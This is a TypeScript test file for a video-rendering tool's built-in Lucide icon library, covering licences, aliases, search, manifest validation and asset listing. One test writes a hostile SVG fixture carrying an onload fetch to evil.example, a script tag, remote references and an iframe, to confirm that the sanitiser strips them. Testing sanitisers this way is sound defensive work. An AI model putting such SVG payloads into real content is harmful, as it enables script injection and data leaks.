import { mkdirSync, readFileSync, writeFileSync } from 'node:fs';
import { createRequire } from 'node:module';
import { dirname, join } from 'node:path';
import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { parseProject, BUILTIN_CATALOG } from '@renderweld/project-schema';
import { PluginRegistry, RenderWeldService, builtinIcons, createMemoryRepositories, featherNames, loadIconLibrary, sanitizeSvg } from '../src/index';
import { fakeEngine, tempDir } from './helpers';

/**
 * Built-in icons (#441): the Lucide SVG files of the pinned lucide-static package, read-only, searchable by name
 * and tag, sanitised like uploads, refused in manifests when unknown or when built-ins are off.
 */

const { dir, cleanup } = tempDir('renderweld-icons-');
afterAll(cleanup);
const pkgDir = dirname(createRequire(import.meta.url).resolve('lucide-static/package.json'));

describe('the built-in icon library', () => {
  const lib = builtinIcons();

  it('comes from the pinned lucide-static package, with its ISC and MIT (Feather) notices next to the files', () => {
    const pinned = JSON.parse(readFileSync(new URL('../package.json', import.meta.url), 'utf8')).dependencies['lucide-static'];
    expect(pinned).toMatch(/^\d+\.\d+\.\d+$/);
    expect(lib.version).toBe(pinned);
    const licence = readFileSync(lib.licenseFile, 'utf8');
    expect(licence).toMatch(/^ISC License/);
    expect(licence).toContain('Lucide Icons and Contributors');
    expect(licence).toContain('The MIT License (MIT)');
    expect(licence).toContain('Cole Bemis');
    expect(dirname(lib.licenseFile)).toBe(dirname(lib.dir));
  });

  it('lists every tagged icon once with its Lucide name and tags; older names are aliases', () => {
    const tags = JSON.parse(readFileSync(join(pkgDir, 'tags.json'), 'utf8')) as Record<string, string[]>;
    expect(lib.icons.length).toBe(Object.keys(tags).length);
    expect(new Set(lib.icons.map((i) => i.name)).size).toBe(lib.icons.length);
    for (const i of lib.icons) {
      expect(i.tags.length, i.name).toBeGreaterThan(0);
      expect(i).toMatchObject({ id: `icon:${i.name}`, kind: 'icon', builtin: true, contentType: 'image/svg+xml', source: `npm:lucide-static@${lib.version}` });
    }
    expect(lib.get('rocket')!.tags).toContain('launch');
    // alert-circle and circle-alert are older names of circle-exclamation-point.
    expect(lib.get('alert-circle')!.name).toBe('circle-exclamation-point');
    expect(lib.get('circle-alert')!.name).toBe('circle-exclamation-point');
    expect(lib.get('circle-exclamation-point')!.aliases).toEqual(expect.arrayContaining(['alert-circle', 'circle-alert']));
    expect(lib.has('not-an-icon')).toBe(false);
  });

  it('marks the icons the licence lists as derived from Feather (MIT) and the others ISC', () => {
    expect(featherNames(readFileSync(lib.licenseFile, 'utf8'))).toContain('alert-circle');
    expect(lib.get('arrow-right')!.license.name).toBe('ISC AND MIT');
    expect(lib.get('circle-exclamation-point')!.license.attribution).toContain('Cole Bemis');
    expect(lib.get('rocket')!.license).toMatchObject({ name: 'ISC', redistributable: true });
  });

  it('every icon goes through the upload SVG sanitiser: the inline SVG is exactly its output', () => {
    for (const i of lib.icons) {
      const file = readFileSync(join(lib.dir, `${i.name}.svg`), 'utf8');
      const clean = sanitizeSvg(file).toString('utf8');
      expect(clean, i.name).toMatch(/^<\?xml version="1.0" encoding="UTF-8"\?>\n<svg xmlns="http:\/\/www.w3.org\/2000\/svg" /);
      // Inline: the same markup without the XML declaration and the namespace attribute (the HTML parser adds it).
      expect(lib.svg(i.name), i.name).toBe(clean.replace(/^<\?xml[^>]*\?>\n<svg xmlns="http:\/\/www.w3.org\/2000\/svg"/, '<svg').trim());
      expect(lib.svg(i.name), i.name).toMatch(/^<svg [^>]* stroke="currentColor"/);
    }
  });

  it('search: an exact name first, then names, then tags; several words must all match', () => {
    expect(lib.search('rocket')[0]!.name).toBe('rocket');
    expect(lib.search('launch').map((i) => i.name)).toContain('rocket');
    expect(lib.search('alert circle')[0]!.name).toBe('circle-exclamation-point');
    const up = lib.search('chart up').map((i) => i.name);
    expect(up.length).toBeGreaterThan(0);
    for (const n of up.slice(0, 5)) expect(n).toMatch(/chart/);
    expect(lib.search('zzzz-nothing')).toEqual([]);
    expect(lib.search('').length).toBe(lib.icons.length);
  });
});

describe('a package that ships a hostile SVG', () => {
  it('is drawn only as the sanitiser leaves it: no script, handler, foreign object or remote reference', () => {
    const pkg = join(dir, 'evil-pkg');
    mkdirSync(join(pkg, 'icons'), { recursive: true });
    writeFileSync(join(pkg, 'package.json'), JSON.stringify({ name: 'lucide-static', version: '0.0.1' }));
    writeFileSync(join(pkg, 'LICENSE'), 'ISC License\n');
    writeFileSync(join(pkg, 'tags.json'), JSON.stringify({ evil: ['bad'] }));
    writeFileSync(
      join(pkg, 'icons', 'evil.svg'),
      '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 24 24" stroke="currentColor" onload="fetch(\'http://evil.example/a\')"><script>alert(1)</script>' +
        '<a href="http://evil.example/"><path d="M1 1h22"/></a><image href="http://evil.example/x.png"/><use href="http://evil.example/s.svg#x"/>' +
        '<foreignObject><iframe xmlns="http://www.w3.org/1999/xhtml" src="http://evil.example/f"></iframe></foreignObject><rect style="fill:url(http://evil.example/p)" width="4" height="4"/></svg>'
    );
    const svg = loadIconLibrary(pkg).svg('evil')!;
    expect(svg).toContain('<path d="M1 1h22"></path>');
    for (const bad of ['script', 'onload', 'evil.example', 'foreignObject', 'iframe', '<image', '<a ']) expect(svg).not.toContain(bad);
  });
});

describe('icon props in manifests', () => {
  const manifest = (icon: string) => ({
    schemaVersion: '0.2',
    projectId: 'p',
    title: 'P',
    output: { width: 320, height: 320, fps: 30, format: 'mp4' },
    scenes: [{ id: 's', engine: 'html', template: 'html-title', durationSeconds: 2, props: { headline: 'Hi', icon } }],
  });
  const issues = (r: ReturnType<typeof parseProject>) => (r.ok ? [] : r.issues);

  it('a catalogue with icons refuses unknown names at the prop path and takes names and aliases', () => {
    const catalog = { ...BUILTIN_CATALOG, icons: builtinIcons() };
    expect(issues(parseProject(manifest('rocket'), { catalog }))).toEqual([]);
    expect(issues(parseProject(manifest('alert-circle'), { catalog }))).toEqual([]);
    expect(issues(parseProject(manifest('rokcet'), { catalog }))).toEqual([{ path: 'scenes.0.props.icon', message: expect.stringMatching(/unknown icon "rokcet".*list_assets kind=icon/) }]);
  });

  it('built-ins off (icons: null) refuses any icon; without an icon set only the form is checked', () => {
    expect(issues(parseProject(manifest('rocket'), { catalog: { ...BUILTIN_CATALOG, icons: null } }))).toEqual([{ path: 'scenes.0.props.icon', message: expect.stringMatching(/assets\.builtins: false/) }]);
    expect(issues(parseProject(manifest('rokcet')))).toEqual([]);
    expect(issues(parseProject(manifest('Rocket!')))[0]!.path).toBe('scenes.0.props.icon');
  });
});

describe('list_assets kind=icon and assets.builtins (service)', () => {
  let svc: RenderWeldService;
  beforeAll(async () => {
    const registry = new PluginRegistry().registerEngine(fakeEngine('html'));
    svc = await RenderWeldService.create(registry, { repositories: createMemoryRepositories(), dataDir: join(dir, 'data'), configSources: { env: { RENDERWELD_LICENCE_MODE: 'off' } } });
  });

  it('finds icons by name and tag, best first, paged with a cursor bound to the search', async () => {
    const byName = (await svc.listAssets({ kind: 'icon', q: 'rocket' })) as { assets: Array<{ name: string; tags: string[] }>; nextCursor: string | null; total: number };
    expect(byName.assets[0]).toMatchObject({ name: 'rocket', kind: 'icon', builtin: true });
    const byTag = (await svc.listAssets({ kind: 'icon', q: 'deployment' })) as typeof byName;
    expect(byTag.assets.map((a) => a.name)).toContain('rocket');
    const first = (await svc.listAssets({ kind: 'icon', q: 'arrow' }, { limit: 10 })) as typeof byName;
    expect(first.assets).toHaveLength(10);
    expect(first.total).toBeGreaterThan(20);
    const second = (await svc.listAssets({ kind: 'icon', q: 'arrow' }, { limit: 10, cursor: first.nextCursor })) as typeof byName;
    expect(second.assets[0]!.name).not.toBe(first.assets[0]!.name);
    await expect(svc.listAssets({ kind: 'icon', q: 'chart' }, { cursor: first.nextCursor })).rejects.toThrow(/cursor is invalid/);
    await expect(svc.listAssets({ kind: 'sound' })).rejects.toThrow(/kind must be "icon"/);
    await expect(svc.listAssets({ q: 'rocket' })).rejects.toThrow(/pass kind=icon/);
  });

  it('validates icon props against the set; assets.builtins false empties the list and refuses icons at once', async () => {
    const m = { schemaVersion: '0.2', projectId: 'icons', title: 'Icons', output: { width: 320, height: 320, fps: 30, format: 'mp4' }, scenes: [{ id: 's', engine: 'html', template: 'html-title', durationSeconds: 2, props: { headline: 'Hi', icon: 'rocket' } }] };
    const ok = await svc.validateManifest(m);
    expect(ok.ok).toBe(true);
    const bad = await svc.validateManifest({ ...m, scenes: [{ ...m.scenes[0]!, props: { headline: 'Hi', icon: 'rokcet' } }] });
    expect(bad.ok).toBe(false);
    await svc.updateConfig({ 'assets.builtins': false });
    try {
      expect(await svc.listAssets({ kind: 'icon', q: 'rocket' })).toMatchObject({ assets: [], nextCursor: null, builtins: false });
      const off = await svc.validateManifest(m);
      expect(off.ok).toBe(false);
      expect(JSON.stringify(off)).toMatch(/assets\.builtins: false/);
    } finally {
      await svc.updateConfig({ 'assets.builtins': null });
    }
    expect((await svc.validateManifest(m)).ok).toBe(true);
  });
});
